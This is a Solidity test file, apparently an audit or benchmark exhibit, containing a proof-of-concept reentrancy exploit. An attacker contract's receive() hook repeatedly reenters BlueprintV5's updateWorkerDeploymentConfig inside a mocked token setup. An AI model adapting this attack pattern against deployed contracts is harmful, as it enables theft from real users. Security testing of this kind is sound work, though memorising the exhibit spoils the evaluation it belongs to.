// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract AttackerContract_9114_L10_r1 {
    BlueprintV5 public blueprint;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reenterCount;
    bool public attacking;

    constructor(address _bp) {
        blueprint = BlueprintV5(_bp);
    }

    function setup(address _token, bytes32 _projectId, bytes32 _requestID) external {
        token = _token;
        projectId = _projectId;
        requestID = _requestID;
    }

    function approveToken(address t, address spender, uint256 amt) external {
        MockERC20(t).approve(spender, amt);
    }

    function createAgent(bytes32 _projectId, string memory _proposal, string memory _url, address _token) external {
        blueprint.createAgentWithToken(_projectId, _proposal, address(0), _url, _token);
    }

    function attack() external payable {
        attacking = true;
        blueprint.updateWorkerDeploymentConfig(token, projectId, requestID, "config1");
        attacking = false;
    }

    receive() external payable {
        if (attacking && reenterCount < 3) {
            reenterCount++;
            blueprint.updateWorkerDeploymentConfig(token, projectId, requestID, "reentrant");
        }
    }
}

contract Exploit_9114_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        AttackerContract_9114_L10_r1 attacker = new AttackerContract_9114_L10_r1(address(blueprint));
        _attacker(address(attacker));
        _victim(workerAddress);
        _protocol(address(blueprint));

        mockToken.mint(address(attacker), 1000e18);
        attacker.approveToken(address(mockToken), address(blueprint), 1000e18);

        bytes32 pid = keccak256("project1");
        attacker.createAgent(pid, "proposal", "url", address(mockToken));
        bytes32 rid = blueprint.getLatestDeploymentRequestID(address(attacker));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, rid);

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, rid, "proof");

        attacker.setup(address(mockToken), pid, rid);
        vm.deal(address(attacker), 10 ether);
        attacker.attack{value: 2 ether}();

        assertGt(attacker.reenterCount(), 0, "reentrancy did not occur");
    }
}
